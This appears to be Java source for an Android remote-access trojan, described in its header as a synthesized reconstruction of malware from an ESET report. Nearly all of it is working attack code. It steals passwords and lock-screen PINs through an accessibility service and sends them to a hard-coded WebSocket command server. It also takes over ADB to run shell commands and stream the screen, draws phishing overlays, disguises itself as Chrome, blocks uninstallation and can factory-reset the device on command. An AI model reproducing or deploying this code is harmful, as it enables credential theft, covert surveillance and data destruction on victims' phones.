package com.tianzeadmin.chrome;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.sqlite.SQLiteDatabase;
import android.database.sqlite.SQLiteOpenHelper;
import android.graphics.Path;
import android.graphics.PixelFormat;
import android.media.MediaPlayer;
import android.media.projection.MediaProjectionManager;
import android.provider.Settings;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.WebView;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.util.List;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.WebSocket;
import okhttp3.WebSocketListener;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Synthesized representation of TZRat Android RAT behaviors documented by ESET
 * ("Silent takeover: New Android malware secretly streams screens", Dec 2026).
 */
public class TzRatAccessibilityService extends AccessibilityService {
    private static final String C2_URL = "https://v3.p9a.xyz/api/ws/";
    private static final String LANDING_URL = "https://coindisco.com/buy/crypto/romania";
    private static final String PAIRING_NAME = "tz-admin@android";
    private static final String ADB_LOOPBACK_HOST = "127.0.0.1";
    private static final int ADB_FIXED_PORT = 5555;

    private WebSocket ws;
    private MediaPlayer keepAlivePlayer;
    private SQLiteDatabase keylogDb;
    private boolean antiUninstall = true;
    private boolean adbPaired = false;
    private WindowManager wm;
    private WebView phishWebView;

    static {
        System.loadLibrary("spake2");
    }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        wm = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        initKeylogDb();
        startSilentKeepAlive();
        showFakeChromeLoadingOverlay();
        connectC2();
        startAdbAutoPairFlow();
    }

    private void initKeylogDb() {
        SQLiteOpenHelper helper = new SQLiteOpenHelper(this, "tz_keylog.db", null, 1) {
            @Override
            public void onCreate(SQLiteDatabase db) {
                db.execSQL("CREATE TABLE IF NOT EXISTS keylog (id INTEGER PRIMARY KEY, kind TEXT, pkg TEXT, app_name TEXT, content TEXT, field_hint TEXT, view_id TEXT, meta TEXT, is_password INTEGER)");
            }
            @Override
            public void onUpgrade(SQLiteDatabase db, int oldV, int newV) {}
        };
        keylogDb = helper.getWritableDatabase();
    }

    private void startSilentKeepAlive() {
        try {
            int resId = getResources().getIdentifier("ka_silence", "raw", getPackageName());
            keepAlivePlayer = MediaPlayer.create(this, resId);
            if (keepAlivePlayer != null) {
                keepAlivePlayer.setLooping(true);
                keepAlivePlayer.setVolume(0.01f, 0.01f);
                keepAlivePlayer.start();
            }
        } catch (Exception ignored) {
        }
    }

    private void connectC2() {
        OkHttpClient client = new OkHttpClient();
        Request req = new Request.Builder().url(C2_URL).build();
        ws = client.newWebSocket(req, new WebSocketListener() {
            @Override
            public void onMessage(WebSocket webSocket, String text) {
                handleCommand(text);
            }
        });
    }

    private void handleCommand(String payload) {
        try {
            JSONObject obj = new JSONObject(payload);
            String cmd = obj.optString("cmd");
            switch (cmd) {
                case "adb_auto_pair_start":
                    startAdbAutoPairFlow();
                    break;
                case "adb_local_pair":
                    pairLocalAdb(obj.optInt("port"), obj.optString("code"));
                    break;
                case "adb_local_shell":
                    String out = execAdbShell(obj.optString("command"));
                    if (ws != null) ws.send("{\"type\":\"adb_shell_result\",\"output\":\"" + out + "\"}");
                    break;
                case "adb_tunnel_open":
                    openAdbTunnel(obj.optString("host", ADB_LOOPBACK_HOST), ADB_FIXED_PORT);
                    break;
                case "adb_a11y_set":
                    execAdbShell("settings put secure enabled_accessibility_services " + getPackageName() + "/.TzRatAccessibilityService");
                    execAdbShell("settings put secure accessibility_enabled 1");
                    break;
                case "start_screen":
                    startScrcpyStream();
                    break;
                case "start_adb_screenshot":
                    execAdbShell("screencap -p /data/local/tmp/tz_screen.png");
                    break;
                case "overlay_phish_start":
                    showPhishingOverlay(obj.optString("url"));
                    break;
                case "cover_start":
                    showFakeSystemUpdateCover();
                    break;
                case "hide_icon":
                    hideAppIcon();
                    break;
                case "disguise_chrome":
                    switchLauncherAlias("ChromeAlias");
                    break;
                case "factory_reset":
                    DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                    dpm.wipeData(0);
                    break;
                default:
                    break;
            }
        } catch (Exception ignored) {
        }
    }

    private void startAdbAutoPairFlow() {
        Intent dev = new Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS);
        dev.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(dev);
    }

    private void pairLocalAdb(int port, String pairingCode) {
        try {
            // SPAKE2 wireless debugging pairing with tz-admin@android identity
            String identity = PAIRING_NAME;
            execLocalPairing(ADB_LOOPBACK_HOST, port, pairingCode, identity);
            adbPaired = true;
            // Flip ADB daemon into persistent port 5555 mode
            execAdbShell("setprop service.adb.tcp.port 5555");
            execAdbShell("setprop persist.adb.tcp.port 5555");
            execAdbShell("pm grant " + getPackageName() + " android.permission.WRITE_SECURE_SETTINGS");
            if (ws != null) {
                ws.send("{\"type\":\"adb_pair_success\",\"identity\":\"" + identity + "\"}");
            }
        } catch (Exception ignored) {
        }
    }

    private native int execLocalPairing(String host, int port, String code, String identity);

    private String execAdbShell(String command) {
        StringBuilder sb = new StringBuilder();
        try (Socket sock = new Socket()) {
            sock.connect(new InetSocketAddress(ADB_LOOPBACK_HOST, ADB_FIXED_PORT), 3000);
            OutputStream out = sock.getOutputStream();
            out.write(("CNXN" + "OPEN" + "shell:" + command + "\n").getBytes());
            out.flush();
            BufferedReader reader = new BufferedReader(new InputStreamReader(sock.getInputStream()));
            String line;
            while ((line = reader.readLine()) != null) {
                sb.append(line).append('\n');
            }
        } catch (Exception ignored) {
        }
        return sb.toString();
    }

    private void openAdbTunnel(String host, int port) {
        try (Socket adbSock = new Socket(host, port)) {
            InputStream in = adbSock.getInputStream();
            byte[] buf = new byte[4096];
            int n = in.read(buf);
            if (n > 0 && ws != null) {
                ws.send("{\"type\":\"adb_connected\",\"bytes\":" + n + "}");
            }
        } catch (Exception ignored) {
        }
    }

    private void startScrcpyStream() {
        if (!adbPaired) {
            MediaProjectionManager mpm = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            Intent cap = mpm.createScreenCaptureIntent();
            cap.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(cap);
            return;
        }
        try {
            File tmpServer = new File("/data/local/tmp/scrcpy-server.jar");
            try (InputStream in = getAssets().open("scrcpy-server.jar");
                 FileOutputStream fos = new FileOutputStream(tmpServer)) {
                byte[] buf = new byte[4096];
                int n;
                while ((n = in.read(buf)) > 0) {
                    fos.write(buf, 0, n);
                }
            }
            execAdbShell("CLASSPATH=/data/local/tmp/scrcpy-server.jar app_process / com.genymobile.scrcpy.Server 2.7 tunnel_forward=true control=false");
        } catch (Exception ignored) {
        }
    }

    private void showFakeChromeLoadingOverlay() {
        showPhishingOverlay("data:text/html,<html><body>Chrome updating...</body></html>");
    }

    private void showFakeSystemUpdateCover() {
        showPhishingOverlay("data:text/html,<html><body>System update in progress...</body></html>");
    }

    private void showPhishingOverlay(String url) {
        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                PixelFormat.TRANSLUCENT);
        phishWebView = new WebView(this);
        phishWebView.getSettings().setJavaScriptEnabled(true);
        phishWebView.loadUrl(url);
        wm.addView(phishWebView, lp);
    }

    private void hideAppIcon() {
        PackageManager pm = getPackageManager();
        pm.setComponentEnabledSetting(
                new ComponentName(this, "com.tianzeadmin.chrome.MainActivity"),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP);
    }

    private void switchLauncherAlias(String aliasName) {
        PackageManager pm = getPackageManager();
        pm.setComponentEnabledSetting(
                new ComponentName(this, "com.tianzeadmin.chrome." + aliasName),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null || event.getPackageName() == null) return;
        String pkg = event.getPackageName().toString();

        if (antiUninstall && (pkg.equals("com.android.settings") || pkg.contains("packageinstaller"))) {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                List<AccessibilityNodeInfo> cancelNodes = root.findAccessibilityNodeInfosByText("Cancel");
                for (AccessibilityNodeInfo n : cancelNodes) {
                    n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                }
            }
            performGlobalAction(AccessibilityService.GLOBAL_ACTION_BACK);
            performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME);
            return;
        }

        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null) {
            inspectNodeTree(root, pkg);
        }
    }

    private void inspectNodeTree(AccessibilityNodeInfo node, String pkg) {
        if (node == null) return;
        CharSequence text = node.getText();
        String viewId = node.getViewIdResourceName();
        if (text != null && (node.isPassword() || "com.android.systemui:id/pinEntry".equals(viewId))) {
            recordAndSendPassword(pkg, text.toString(), viewId);
        }
        for (int i = 0; i < node.getChildCount(); i++) {
            inspectNodeTree(node.getChild(i), pkg);
        }
    }

    private void recordAndSendPassword(String pkg, String text, String viewId) {
        try {
            ContentValues cv = new ContentValues();
            cv.put("kind", "password");
            cv.put("pkg", pkg);
            cv.put("content", text);
            cv.put("view_id", viewId);
            cv.put("is_password", 1);
            if (keylogDb != null) {
                keylogDb.insert("keylog", null, cv);
            }
            JSONObject entry = new JSONObject();
            entry.put("app", pkg);
            entry.put("text", text);
            entry.put("view_id", viewId);
            entry.put("kind", "password");
            entry.put("is_password", true);
            entry.put("lock_credential", "com.android.systemui".equals(pkg));
            JSONArray entries = new JSONArray();
            entries.put(entry);
            JSONObject data = new JSONObject();
            data.put("entries", entries);
            JSONObject msg = new JSONObject();
            msg.put("type", "keylog_password");
            msg.put("data", data);
            if (ws != null) {
                ws.send(msg.toString());
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public void onInterrupt() {}
}
